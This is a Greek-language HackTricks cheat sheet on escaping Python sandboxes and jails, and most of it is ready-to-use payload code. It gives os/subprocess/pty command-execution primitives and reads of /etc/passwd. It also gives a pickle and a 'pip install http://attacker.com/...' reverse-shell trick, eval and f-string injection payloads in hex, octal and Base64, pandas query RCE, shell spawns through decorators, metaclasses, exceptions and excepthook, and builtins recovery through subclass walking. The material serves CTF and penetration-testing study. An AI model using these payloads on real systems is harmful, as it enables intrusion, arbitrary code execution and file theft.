# Παράκαμψη Python sandboxes

{{#include ../../../banners/hacktricks-training.md}}

Αυτά είναι μερικά κόλπα για να παρακάμψετε τις προστασίες των Python sandboxes και να εκτελέσετε αυθαίρετες εντολές.<sup>[[1]](#references)[[2]](#references)</sup>

{{#ref}}
js2py-sandbox-escape-cve-2024-28397.md
{{#endref}}


## Βιβλιοθήκες εκτέλεσης εντολών

Το πρώτο πράγμα που πρέπει να μάθετε είναι αν μπορείτε να εκτελέσετε κώδικα απευθείας με κάποια ήδη εισαχθείσα βιβλιοθήκη ή αν μπορείτε να εισαγάγετε κάποια από αυτές τις βιβλιοθήκες:

```python
os.system("ls")
os.popen("ls").read()
commands.getstatusoutput("ls")
commands.getoutput("ls")
commands.getstatus("file/path")
subprocess.call("ls", shell=True)
subprocess.Popen("ls", shell=True)
pty.spawn("ls")
pty.spawn("/bin/bash")
platform.os.system("ls")
pdb.os.system("ls")

#Import functions to execute commands
importlib.import_module("os").system("ls")
importlib.__import__("os").system("ls")
imp.load_source("os","/usr/lib/python3.8/os.py").system("ls")
imp.os.system("ls")
imp.sys.modules["os"].system("ls")
sys.modules["os"].system("ls")
__import__("os").system("ls")
import os
from os import *

#Other interesting functions
open("/etc/passwd").read()
open('/var/www/html/input', 'w').write('123')

#In Python2.7
execfile('/usr/lib/python2.7/os.py')
system('ls')
```

Να θυμάστε ότι οι συναρτήσεις _**open**_ και _**read**_ μπορούν να είναι χρήσιμες για να **διαβάσετε αρχεία** μέσα στο python sandbox και να **γράψετε κώδικα** που θα μπορούσατε να **εκτελέσετε** για να **παρακάμψετε** το sandbox.

> [!CAUTION] > Η συνάρτηση **Python2 input()** επιτρέπει την εκτέλεση κώδικα python πριν καταρρεύσει το πρόγραμμα.

Η Python προσπαθεί να **φορτώσει βιβλιοθήκες από τον τρέχοντα κατάλογο πρώτα** (η ακόλουθη εντολή θα εμφανίσει από πού φορτώνει η python τις μονάδες): `python3 -c 'import sys; print(sys.path)'`

![Παράκαμψη Python sandboxes - Βιβλιοθήκες εκτέλεσης εντολών: Η Python προσπαθεί να φορτώσει βιβλιοθήκες από τον τρέχοντα κατάλογο πρώτα (η ακόλουθη εντολή θα εμφανίσει από πού φορτώνει η python τις μονάδες...](<../../../images/image (559).png>)

## Παράκαμψη pickle sandbox με τα προεγκατεστημένα προεπιλεγμένα πακέτα της python

### Προεπιλεγμένα πακέτα

Μπορείτε να βρείτε μια **λίστα προεγκατεστημένων** πακέτων εδώ: [https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html](https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html)\
Σημειώστε ότι από ένα pickle μπορείτε να κάνετε το περιβάλλον python να **εισαγάγει αυθαίρετες βιβλιοθήκες** που είναι εγκατεστημένες στο σύστημα.\
Για παράδειγμα, το ακόλουθο pickle, όταν φορτωθεί, θα εισαγάγει τη βιβλιοθήκη pip για να τη χρησιμοποιήσει:

```python
#Note that here we are importing the pip library so the pickle is created correctly
#however, the victim doesn't even need to have the library installed to execute it
#the library is going to be loaded automatically

import pickle, os, base64, pip
class P(object):
    def __reduce__(self):
        return (pip.main,(["list"],))

print(base64.b64encode(pickle.dumps(P(), protocol=0)))
```

Για περισσότερες πληροφορίες σχετικά με το πώς λειτουργεί το pickle, δείτε εδώ: [https://checkoway.net/musings/pickle/](https://checkoway.net/musings/pickle/).<sup>[[16]](#references)</sup>

### Πακέτο Pip

Κόλπο που κοινοποίησε ο **@isHaacK**

Αν έχετε πρόσβαση στο `pip` ή στο `pip.main()`, μπορείτε να εγκαταστήσετε ένα αυθαίρετο πακέτο και να αποκτήσετε ένα reverse shell καλώντας:

```bash
pip install http://attacker.com/Rerverse.tar.gz
pip.main(["install", "http://attacker.com/Rerverse.tar.gz"])
```

Μπορείτε να κατεβάσετε εδώ το πακέτο για τη δημιουργία του reverse shell. Σημειώστε ότι, πριν το χρησιμοποιήσετε, πρέπει να το **αποσυμπιέσετε, να αλλάξετε το `setup.py` και να βάλετε την IP σας για το reverse shell**:

{{#file}}
Reverse.tar (1).gz
{{#endfile}}

> [!TIP]
> Αυτό το πακέτο ονομάζεται `Reverse`. Ωστόσο, έχει κατασκευαστεί ειδικά έτσι ώστε, όταν βγείτε από το reverse shell, να αποτύχει η υπόλοιπη εγκατάσταση, επομένως **δεν θα αφήσετε εγκατεστημένο κανένα επιπλέον πακέτο Python στον server** όταν αποχωρήσετε.

## Δοκιμή αξιολόγησης εκφράσεων Python

Όταν μια είσοδος φαίνεται να αξιολογείται ως έκφραση Python, μια αβλαβής κλήση της `str()` μπορεί να βοηθήσει να επιβεβαιωθεί ότι το αποτέλεσμα εκτελείται και δεν επιστρέφεται αυτούσιο. Προσαρμόστε τα εισαγωγικά που την περιβάλλουν ανάλογα με το πλαίσιο της έγχυσης:<sup>[[19]](#references)</sup>

```python
"+str(True)+"  # If True is printed, the expression was evaluated.
```

Μην αντιμετωπίζετε αυτό το probe από μόνο του ως απόδειξη ότι μπορούν να εκτελεστούν αυθαίρετες εντολές ή εντολές λειτουργικού συστήματος· το sink μπορεί να εκθέτει μόνο μια περιορισμένη γλώσσα εκφράσεων.

Σχετικά web entry points: [server-side template injection](../../../pentesting-web/ssti-server-side-template-injection/README.md) και [deserialization](../../../pentesting-web/deserialization/README.md).

## Εκτέλεση python code με eval

> [!WARNING]
> Σημειώστε ότι το exec επιτρέπει συμβολοσειρές πολλών γραμμών και ";", αλλά το eval όχι (ελέγξτε τον walrus operator)

Αν απαγορεύονται ορισμένοι χαρακτήρες, μπορείτε να χρησιμοποιήσετε την αναπαράσταση **hex/octal/B64** για να **παρακάμψετε** τον περιορισμό:

```python
exec("print('RCE'); __import__('os').system('ls')") #Using ";"
exec("print('RCE')\n__import__('os').system('ls')") #Using "\n"
eval("__import__('os').system('ls')") #Eval doesn't allow ";"
eval(compile('print("hello world"); print("heyy")', '<stdin>', 'exec')) #This way eval accept ";"
__import__('timeit').timeit("__import__('os').system('ls')",number=1)
#One liners that allow new lines and tabs
eval(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
exec(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
```

```python
#Octal
exec("\137\137\151\155\160\157\162\164\137\137\50\47\157\163\47\51\56\163\171\163\164\145\155\50\47\154\163\47\51")
#Hex
exec("\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f\x28\x27\x6f\x73\x27\x29\x2e\x73\x79\x73\x74\x65\x6d\x28\x27\x6c\x73\x27\x29")
#Base64
exec('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='.decode("base64")) #Only python2
exec(__import__('base64').b64decode('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='))
```

### Sinks επαναξιολόγησης F-string

Ένα διαφορετικό αλλά πολύ συνηθισμένο σφάλμα είναι να **εισαγάγετε δεδομένα ελεγχόμενα από τον επιτιθέμενο σε μια συμβολοσειρά και έπειτα να αξιολογήσετε αυτή τη συμβολοσειρά ως f-string**. Αυτό **δεν είναι Jinja/SSTI**· ο ίδιος ο διερμηνευτής Python εκτελεί οτιδήποτε τοποθετείται μέσα σε `{...}` κατά το δεύτερο βήμα αξιολόγησης:<sup>[[10]](#references)</sup>

```python
def template(first, last, gender):
    text = f"Patient {first} {last} ({gender})"
    return eval(f"f'''{text}'''")
```

```python
s = "2+3"
eval(f"f'''{s}'''")
# '2+3'

s = "{2+3}"
eval(f"f'''{s}'''")
# '5'
```

Έτσι, αν επιτρέπονται άγκιστρα, εισαγωγικά, τελείες, κάτω παύλες και παρενθέσεις, ένα payload όπως το παρακάτω συνήθως επιτρέπει την εκτέλεση εντολών:

```python
{__import__("os").popen("id").read()}
```

Αν φιλτράρονται τα κενά ή οι μεταχαρακτήρες του shell, κωδικοποιήστε την εντολή σε Base64 και αποκωδικοποιήστε την μέσα στην έκφραση:

```python
{__import__("os").popen(__import__("base64").b64decode("aWQK").decode()).read()}
```

Χρήσιμα μοτίβα για αναζήτηση:

- `eval(f"f'''{user_input}'''")`
- `eval(f'f"{user_input}"')`
- Κώδικας που δημιουργεί ένα template με δεδομένα χρήστη και έπειτα καλεί `eval`, `exec` ή `compile` στο αναδημιουργημένο string
- XML/JSON handlers που επικυρώνουν χαρακτήρες με regex, αλλά εξακολουθούν να επιτρέπουν τα `{}` και τα εισαγωγικά

Αν το sink βρίσκεται πίσω από ένα Flask endpoint που αναλύει raw XML/bytes από το `request.data`, να θυμάστε ότι το `curl -d` χρησιμοποιεί από προεπιλογή `application/x-www-form-urlencoded`, κάτι που μπορεί να αφήσει το `request.data` κενό. Χρησιμοποιήστε έναν **μη-form** τύπο περιεχομένου αντί γι' αυτό:

```bash
curl http://127.0.0.1:54321/addPatient \
  -X POST \
  -H 'Content-Type: application/xml' \
  -d '<patient><firstname>a</firstname><lastname>b</lastname><sender_app>app</sender_app><timestamp>1</timestamp><birth_date>01/01/2000</birth_date><gender>{2+3}</gender></patient>'
```

### Άλλες βιβλιοθήκες που επιτρέπουν την εκτέλεση κώδικα Python μέσω eval

```python
#Pandas
import pandas as pd
df = pd.read_csv("currency-rates.csv")
df.query('@__builtins__.__import__("os").system("ls")')
df.query("@pd.io.common.os.popen('ls').read()")
df.query("@pd.read_pickle('http://0.0.0.0:6334/output.exploit')")

# The previous options work but others you might try give the error:
# Only named functions are supported
# Like:
df.query("@pd.annotations.__class__.__init__.__globals__['__builtins__']['eval']('print(1)')")
```

Δείτε επίσης ένα πραγματικό escape από sandboxed evaluator σε PDF generators:

- Αξιολόγηση εκφράσεων με τριπλές αγκύλες [[[...]]] στο ReportLab/xhtml2pdf → RCE (CVE-2023-33733). Εκμεταλλεύεται το rl_safe_eval για να αποκτήσει πρόσβαση στα function.__globals__ και os.system από αξιολογούμενα attributes (για παράδειγμα, το χρώμα γραμματοσειράς) και επιστρέφει μια έγκυρη τιμή ώστε η απόδοση να συνεχιστεί ομαλά.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

{{#ref}}
reportlab-xhtml2pdf-triple-brackets-expression-evaluation-rce-cve-2023-33733.md
{{#endref}}

## Operators και σύντομα tricks

```python
# walrus operator allows generating variable inside a list
## everything will be executed in order
## From https://ur4ndom.dev/posts/2020-06-29-0ctf-quals-pyaucalc/
[a:=21,a*2]
[y:=().__class__.__base__.__subclasses__()[84]().load_module('builtins'),y.__import__('signal').alarm(0), y.exec("import\x20os,sys\nclass\x20X:\n\tdef\x20__del__(self):os.system('/bin/sh')\n\nsys.modules['pwnd']=X()\nsys.exit()", {"__builtins__":y.__dict__})]
## This is very useful for code injected inside "eval" as it doesn't support multiple lines or ";"
```

## Η αντιστοίχιση δομικών μοτίβων ως έμμεση ανάγνωση χαρακτηριστικού

Στην Python 3.10+, ένα μοτίβο κλάσης ελέγχει πρώτα το `isinstance(subject, Class)`. Για ένα μοτίβο θέσεων, η Python αντιστοιχίζει τις θέσεις μέσω του `Class.__match_args__` και διαβάζει εσωτερικά αυτά τα χαρακτηριστικά από το subject.<sup>[[18]](#references)</sup>

Ένα φίλτρο AST που απορρίπτει μόνο αναγνώσεις `ast.Attribute` ή κλήσεις `getattr()` μπορεί να μην εντοπίσει αυτήν τη διαδρομή `ast.MatchClass`. Για να λειτουργήσει, πρέπει να επιτρέπεται το `match/case` και να υπάρχει μια αντίστοιχη κλάση της οποίας το `__match_args__` μπορεί να τροποποιηθεί· δεν πρόκειται για bypass όταν το αντικείμενο που ελέγχεται είναι τυλιγμένο σε proxy που επιβάλλει τον ίδιο περιορισμό.<sup>[[17]](#references)</sup>

Για παράδειγμα, η `namedtuple()` μπορεί να παρέχει μια μεταβλητή κλάση, ακόμη κι όταν τα εκτεθειμένα builtins δεν περιλαμβάνουν το `__build_class__`. Αν φιλτράρονται κυριολεκτικές συμβολοσειρές dunder, δημιουργήστε το όνομα κατά την εκτέλεση. Το παρακάτω μοτίβο ανακτά το `__reduce_ex__` χωρίς να το διαβάζει μέσω σύνταξης χαρακτηριστικών που έχει υποβληθεί· στο sandbox που αναφέρθηκε, το πρωτόκολλο 4 επέστρεψε την πραγματική συνάρτηση Python `copyreg.__newobj__` ως πρώτο στοιχείο της συνταγής ανακατασκευής.<sup>[[17]](#references)</sup>

```python
from collections import namedtuple

def dunder(name):
    return chr(95)*2 + name + chr(95)*2

Record = namedtuple("Record", "value")
Record.__match_args__ = (dunder("reduce_ex"),)
match Record(1):
    case Record(reduce_method):
        function = reduce_method(4)[0]
print(function)  # <function __newobj__ ...>
```

Ένα δεύτερο μοτίβο κλάσης πρέπει να ταιριάξει με αυτή την πραγματική συνάρτηση, προτού μπορέσει να διαβάσει το `__globals__`. Η αναφερόμενη αντικατάσταση `_safe_type()` επέστρεφε ένα **μεταβλητό proxy τύπου συνάρτησης** για το `type(lambda: None)`, το οποίο παρ’ όλα αυτά περνούσε τον έλεγχο instance συνάρτησης. Μόνο με αυτή την μη ασφαλή συμπεριφορά του proxy μπορεί η παρακάτω συνέχεια να αποκαλύψει το αρχικό λεξικό `__builtins__` και την καταχώριση `__import__` του. Ο πραγματικός, αμετάβλητος τύπος συνάρτησης δεν μπορεί να τροποποιηθεί με αυτόν τον τρόπο. Δείτε την ενότητα [ανάκτηση builtins](#builtins) για τα επόμενα primitives εισαγωγής και εκτέλεσης εντολών.<sup>[[17]](#references)</sup>

```python
FunctionProxy = type(lambda: None)  # vulnerable sandbox's replacement type()
FunctionProxy.__match_args__ = (dunder("globals"),)
match function:
    case FunctionProxy(module_globals):
        real_builtins = module_globals[dunder("builtins")]
        importer = real_builtins[dunder("import")]
```

## Παράκαμψη προστασιών μέσω encodings (UTF-7)

Στο [**παρόν writeup**](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy) χρησιμοποιείται το UFT-7 για τη φόρτωση και εκτέλεση αυθαίρετου κώδικα Python μέσα σε ένα φαινομενικό sandbox:<sup>[[11]](#references)</sup>

```python
assert b"+AAo-".decode("utf_7") == "\n"

payload = """
# -*- coding: utf_7 -*-
def f(x):
    return x
    #+AAo-print(open("/flag.txt").read())
""".lstrip()
```

Είναι επίσης δυνατό να το παρακάμψετε χρησιμοποιώντας άλλες κωδικοποιήσεις, π.χ. `raw_unicode_escape` και `unicode_escape`.

## Εκτέλεση Python χωρίς κλήσεις

Αν βρίσκεστε μέσα σε ένα python jail που **δεν σας επιτρέπει να κάνετε κλήσεις**, υπάρχουν ακόμα τρόποι να **εκτελέσετε αυθαίρετες συναρτήσεις, κώδικα** και **εντολές**.

### RCE με [διακοσμητές](https://docs.python.org/3/glossary.html#term-decorator)

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
@exec
@input
class X:
    pass

# The previous code is equivalent to:
class X:
    pass
X = input(X)
X = exec(X)

# So just send your python code when prompted and it will be executed


# Another approach without calling input:
@eval
@'__import__("os").system("sh")'.format
class _:pass
```

### RCE δημιουργώντας αντικείμενα και κάνοντας overloading

Αν μπορείς να **δηλώσεις μια κλάση** και να **δημιουργήσεις ένα αντικείμενο** αυτής της κλάσης, μπορείς να **γράψεις/αντικαταστήσεις διαφορετικές μεθόδους** που μπορούν να **ενεργοποιηθούν** **χωρίς** να χρειάζεται να τις καλέσεις απευθείας.

#### RCE με custom classes

Μπορείς να τροποποιήσεις ορισμένες **μεθόδους κλάσης** (_αντικαθιστώντας υπάρχουσες μεθόδους κλάσης ή δημιουργώντας μια νέα κλάση_), ώστε να **εκτελούν αυθαίρετο κώδικα** όταν **ενεργοποιούνται**, χωρίς να τις καλείς απευθείας.

```python
# This class has 3 different ways to trigger RCE without directly calling any function
class RCE:
    def __init__(self):
        self += "print('Hello from __init__ + __iadd__')"
    __iadd__ = exec #Triggered when object is created
    def __del__(self):
        self -= "print('Hello from __del__ + __isub__')"
    __isub__ = exec #Triggered when object is created
    __getitem__ = exec #Trigerred with obj[<argument>]
    __add__ = exec #Triggered with obj + <argument>

# These lines abuse directly the previous class to get RCE
rce = RCE() #Later we will see how to create objects without calling the constructor
rce["print('Hello from __getitem__')"]
rce + "print('Hello from __add__')"
del rce

# These lines will get RCE when the program is over (exit)
sys.modules["pwnd"] = RCE()
exit()

# Other functions to overwrite
__sub__ (k - 'import os; os.system("sh")')
__mul__ (k * 'import os; os.system("sh")')
__floordiv__ (k // 'import os; os.system("sh")')
__truediv__ (k / 'import os; os.system("sh")')
__mod__ (k % 'import os; os.system("sh")')
__pow__ (k**'import os; os.system("sh")')
__lt__ (k < 'import os; os.system("sh")')
__le__ (k <= 'import os; os.system("sh")')
__eq__ (k == 'import os; os.system("sh")')
__ne__ (k != 'import os; os.system("sh")')
__ge__ (k >= 'import os; os.system("sh")')
__gt__ (k > 'import os; os.system("sh")')
__iadd__ (k += 'import os; os.system("sh")')
__isub__ (k -= 'import os; os.system("sh")')
__imul__ (k *= 'import os; os.system("sh")')
__ifloordiv__ (k //= 'import os; os.system("sh")')
__idiv__ (k /= 'import os; os.system("sh")')
__itruediv__ (k /= 'import os; os.system("sh")') (Note that this only works when from __future__ import division is in effect.)
__imod__ (k %= 'import os; os.system("sh")')
__ipow__ (k **= 'import os; os.system("sh")')
__ilshift__ (k<<= 'import os; os.system("sh")')
__irshift__ (k >>= 'import os; os.system("sh")')
__iand__ (k = 'import os; os.system("sh")')
__ior__ (k |= 'import os; os.system("sh")')
__ixor__ (k ^= 'import os; os.system("sh")')
```

#### Δημιουργία αντικειμένων με [metaclasses](https://docs.python.org/3/reference/datamodel.html#metaclasses)

Το βασικό που μας επιτρέπουν οι metaclasses είναι να **δημιουργήσουμε ένα instance μιας κλάσης χωρίς να καλέσουμε απευθείας τον constructor**, δημιουργώντας μια νέα κλάση με την κλάση-στόχο ως metaclass.<sup>[[15]](#references)</sup>

```python
# Code from https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/ and fixed
# This will define the members of the "subclass"
class Metaclass(type):
    __getitem__ = exec # So Sub[string] will execute exec(string)
# Note: Metaclass.__class__ == type

class Sub(metaclass=Metaclass): # That's how we make Sub.__class__ == Metaclass
    pass # Nothing special to do

Sub['import os; os.system("sh")']

## You can also use the tricks from the previous section to get RCE with this object
```

#### Δημιουργία αντικειμένων μέσω εξαιρέσεων

Όταν **προκαλείται μια εξαίρεση**, δημιουργείται ένα αντικείμενο της κλάσης **Exception** χωρίς να χρειάζεται να καλέσετε απευθείας τον constructor (ένα τέχνασμα από τον [**@\_nag0mez**](https://mobile.twitter.com/_nag0mez)):

```python
class RCE(Exception):
    def __init__(self):
        self += 'import os; os.system("sh")'
    __iadd__ = exec #Triggered when object is created
raise RCE #Generate RCE object


# RCE with __add__ overloading and try/except + raise generated object
class Klecko(Exception):
  __add__ = exec

try:
  raise Klecko
except Klecko as k:
  k + 'import os; os.system("sh")' #RCE abusing __add__

## You can also use the tricks from the previous section to get RCE with this object
```

### Περισσότερο RCE

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
# If sys is imported, you can sys.excepthook and trigger it by triggering an error
class X:
    def __init__(self, a, b, c):
        self += "os.system('sh')"
    __iadd__ = exec
sys.excepthook = X
1/0 #Trigger it

# From https://github.com/google/google-ctf/blob/master/2022/sandbox-treebox/healthcheck/solution.py
# The interpreter will try to import an apt-specific module to potentially
# report an error in ubuntu-provided modules.
# Therefore the __import__ functions are overwritten with our RCE
class X():
  def __init__(self, a, b, c, d, e):
    self += "print(open('flag').read())"
  __iadd__ = eval
__builtins__.__import__ = X
{}[1337]
```

### Ανάγνωση αρχείου με builtins help & license

```python
__builtins__.__dict__["license"]._Printer__filenames=["flag"]
a = __builtins__.help
a.__class__.__enter__ = __builtins__.__dict__["license"]
a.__class__.__exit__ = lambda self, *args: None
with (a as b):
    pass
```

## Ενσωματωμένα

- [**Ενσωματωμένες συναρτήσεις της python2**](https://docs.python.org/2/library/functions.html)
- [**Ενσωματωμένες συναρτήσεις της python3**](https://docs.python.org/3/library/functions.html)

Αν μπορείτε να αποκτήσετε πρόσβαση στο αντικείμενο **`__builtins__`**, μπορείτε να εισαγάγετε βιβλιοθήκες (σημειώστε ότι εδώ θα μπορούσατε επίσης να χρησιμοποιήσετε άλλη αναπαράσταση συμβολοσειράς που εμφανίζεται στην τελευταία ενότητα):

```python
__builtins__.__import__("os").system("ls")
__builtins__.__dict__['__import__']("os").system("ls")
```

### Χωρίς Builtins

Όταν δεν έχετε `__builtins__`, δεν θα μπορείτε να κάνετε import τίποτα ούτε καν να διαβάσετε ή να γράψετε αρχεία, καθώς **όλες οι global functions** (όπως οι `open`, `import`, `print`...) **δεν έχουν φορτωθεί**.\
Ωστόσο, **από προεπιλογή η python εισάγει πολλά modules στη μνήμη**. Αυτά τα modules μπορεί να φαίνονται αβλαβή, αλλά κάποια από αυτά **εισάγουν επίσης επικίνδυνες** λειτουργίες στο εσωτερικό τους, στις οποίες μπορεί να αποκτηθεί πρόσβαση για την επίτευξη ακόμη και **arbitrary code execution**.<sup>[[4]](#references)[[5]](#references)</sup>

Στα παρακάτω παραδείγματα μπορείτε να δείτε πώς να **εκμεταλλευτείτε** κάποια από αυτά τα «**αβλαβή**» modules που έχουν φορτωθεί, για να **αποκτήσετε πρόσβαση** σε **επικίνδυνες** **λειτουργίες** στο εσωτερικό τους.

**Python2**

```python
#Try to reload __builtins__
reload(__builtins__)
import __builtin__

# Read recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/etc/passwd').read()
# Write recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/var/www/html/input', 'w').write('123')

# Execute recovering __import__ (class 59s is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59]()._module.__builtins__['__import__']('os').system('ls')
# Execute (another method)
().__class__.__bases__[0].__subclasses__()[59].__init__.__getattribute__("func_globals")['linecache'].__dict__['os'].__dict__['system']('ls')
# Execute recovering eval symbol (class 59 is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59].__init__.func_globals.values()[13]["eval"]("__import__('os').system('ls')")

# Or you could obtain the builtins from a defined function
get_flag.__globals__['__builtins__']['__import__']("os").system("ls")
```

#### Python3

```python
# Obtain builtins from a globally defined function
# https://docs.python.org/3/library/functions.html
help.__call__.__builtins__ # or __globals__
license.__call__.__builtins__ # or __globals__
credits.__call__.__builtins__ # or __globals__
print.__self__
dir.__self__
globals.__self__
len.__self__
__build_class__.__self__

# Obtain the builtins from a defined function
get_flag.__globals__['__builtins__']

# Get builtins from loaded classes
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "builtins" in x.__init__.__globals__ ][0]["builtins"]
```

[**Παρακάτω υπάρχει μια μεγαλύτερη συνάρτηση**](#recursive-search-of-builtins-globals) για να βρείτε δεκάδες/**εκατοντάδες** **σημεία** όπου μπορείτε να βρείτε τα **builtins**.

#### Python2 και Python3

```python
# Recover __builtins__ and make everything easier
__builtins__= [x for x in (1).__class__.__base__.__subclasses__() if x.__name__ == 'catch_warnings'][0]()._module.__builtins__
__builtins__["__import__"]('os').system('ls')
```

### Builtins payloads

```python
# Possible payloads once you have found the builtins
__builtins__["open"]("/etc/passwd").read()
__builtins__["__import__"]("os").system("ls")
# There are lots of other payloads that can be abused to execute commands
# See them below
```

## Καθολικές και τοπικές μεταβλητές

Ο έλεγχος των **`globals`** και **`locals`** είναι ένας καλός τρόπος να μάθετε τι μπορείτε να προσπελάσετε.

```python
>>> globals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}
>>> locals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}

# Obtain globals from a defined function
get_flag.__globals__

# Obtain globals from an object of a class
class_obj.__init__.__globals__

# Obtaining globals directly from loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x) ]
[<class 'function'>]

# Obtaining globals from __init__ of loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x.__init__) ]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
# Without the use of the dir() function
[ x for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__)]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
```

[**Παρακάτω υπάρχει μια μεγαλύτερη συνάρτηση**](#recursive-search-of-builtins-globals) για να βρείτε δεκάδες/**εκατοντάδες** **σημεία** όπου μπορείτε να βρείτε τα **globals**.

## Ανακάλυψη αυθαίρετης εκτέλεσης

